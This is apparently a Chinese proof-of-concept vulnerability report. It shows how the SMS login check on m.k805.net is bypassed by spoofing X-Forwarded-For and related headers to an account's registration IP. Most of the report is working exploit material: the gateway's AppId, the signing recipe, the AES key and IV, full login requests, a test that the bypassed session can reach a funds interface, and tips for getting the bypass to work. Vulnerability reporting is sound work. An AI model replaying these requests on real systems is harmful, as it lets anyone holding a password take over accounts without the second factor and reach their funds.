# m.k805.net 登录短信风控（GW_100002）可被伪造 XFF 绕过 —— XFF=账号注册 IP 即免短信二次验证登录

## 原理
GW_100002「登陆存在风险,请输入短信验证码!」的风控判定完全基于客户端可伪造的
X-Forwarded-For / X-Real-IP / CF-Connecting-IP：逻辑等价于「当前源 IP ≠ 该账号注册 IP → 判风险、要求短信」。
同一账号 + 同一正确口令，XFF=账号注册 IP 时 loginByName 直接 errCode=0000 登录成功、不下发/不校验任何短信；
XFF 换成任意其他 IP 才返回 GW_100002。deviceId 头与风控无关（带 deviceId + 旧 IP 仍拦；不带 deviceId + 注册 IP 放行）。
短信验证本应是口令之后的第二道防线，被此漏洞完全旁路。

## 前置条件
- 已知目标账号口令（自建账号即满足；示例为靶场自建号 c10764550，口令 <REDACTED>）
- 已知该账号注册时使用的源 IP（自建即已知；示例 117.50.10.10）
- 账号未绑定短信/邮箱/验证器时最有代表性（示例号解密体 mobileNoBind=0 / emailBind=0 / authenBind=0）
- 网关协议要素（前端 JS 逆出，与同族 glaxy 风格网关一致）：
  - AppId: kTyhcjaYlpiGTS2K6inh2HjuYmJwFtfD；productId: PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2
  - Sign = md5( JSON 按 key 降序拼接 + qid + appId + "1.0.0" )，Qid 随机，头 v: 1.0.0，domainName: m.k805.net
  - 响应体 AES-128-CBC，key=iv=pJK8xVrtLrBHhW4r；请求带 needEncrypt: 1 时走加密通道
  - 口令字段为 RSA-PKCS1v15 加密后的密文

## 复现步骤（判据内嵌）

### 1) 取匿名会话
```
POST https://m.k805.net/api/webToken
Headers:
  AppId: kTyhcjaYlpiGTS2K6inh2HjuYmJwFtfD
  Sign: md5(desc-sort(JSON)+qid+appId+"1.0.0")
  Qid: <random>
  v: 1.0.0
  domainName: m.k805.net
  Origin: https://m.k805.net
  Referer: https://m.k805.net/login
  X-Forwarded-For / X-Real-IP / CF-Connecting-IP: 117.50.10.10
  Content-Type: application/json
Body: {"productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2"}
```
→ {"head":{"errCode":"0000"},"body":{"info":"<base64>"}}；base64 解出 {deviceId, u2token, token}
（deviceId 每会话随机、非账号绑定）

### 2) 放行组：XFF=账号注册 IP 登录
```
POST https://m.k805.net/api/customer/loginByName
Headers: 同步骤 1 + needEncrypt: 1 + token: <webToken token> + u2token: <webToken u2token>
         + X-Forwarded-For / X-Real-IP / CF-Connecting-IP: 117.50.10.10（可不带 deviceId）
Body: {"loginName":"c10764550","password":"<RSA-PKCS1v15(口令)>","productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2"}
```
→ {"head":{"errCode":"0000","errMsg":"操作成功","encrypted":true},"body":"<AES>"}
AES 解出 {"loginName":"c10764550","mobileNoBind":"0","faType":0,...} —— 登录成功，未触发短信验证

### 3) 拦截对照组（阴性）：同一请求仅换 IP 头
同步骤 2，但 X-Forwarded-For / X-Real-IP / CF-Connecting-IP 改为 120.85.0.1（或 61.139.2.69，可带 deviceId 头）
→ {"head":{"errCode":"GW_100002","errMsg":"登陆存在风险,请输入短信验证码!"}}，AES 解 {"faType":2,"unBindType":"2"}
步骤 2 与 3 形成分叉 = 差异只由可伪造的源 IP 头决定，绕过坐实。

### 4) 确认放行后的会话已被网关认证
```
POST https://m.k805.net/api/deposit/queryDepositCounter
Headers: token / u2token 同步骤 1 的匿名 webToken + deviceId 头 + X-Forwarded-For: 117.50.10.10
Body: {"loginName":"c10764550","productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2","transferType":"0"}
```
→ {"head":{"errCode":"0000"},"body":"<AES>"}；AES 解出 {"s0":"8e36a793cc1ad24277edbf857928b9a7","disableSell":1,"disableBuy":0,...}
（s0 为会话级临时 desk 凭据，样例值早失效；证明同一匿名 webToken 会话经放行登录后可访问登录态资金接口）

## 失败时常见原因
- 换任何 XFF 仍是 GW_100002：网关正确信任配置、只取真实出口 IP，此路不通
- 只设了 X-Forwarded-For 一个头：有的实现取 X-Real-IP 或 CF-Connecting-IP，三个头设同值最稳
- errCode 非 0000 也非 GW_100002：多为 Sign/Qid/AppId 头拼错、口令 RSA 配方错或响应 AES key/padding 错
- 账号绑定了短信/验证器：注册 IP 放行登录这一步仍成立，但后续敏感操作可能另有验证门
- 与 deviceId 无关：带 deviceId + 旧 IP 仍拦、不带 deviceId + 注册 IP 放行，别浪费时间在设备指纹上

## 产物对照（原始证据文件名）
resp_9509_login_v1c_nodev_buildip.txt（放行）/ resp_9509_login_v1b_devhdr_oldip.txt（拦截+deviceId）
/ resp_9509_login_v1d_unrelatedip.txt（拦截+无关IP）/ resp_9509_depcounter_sess.txt（登录后会话已认证）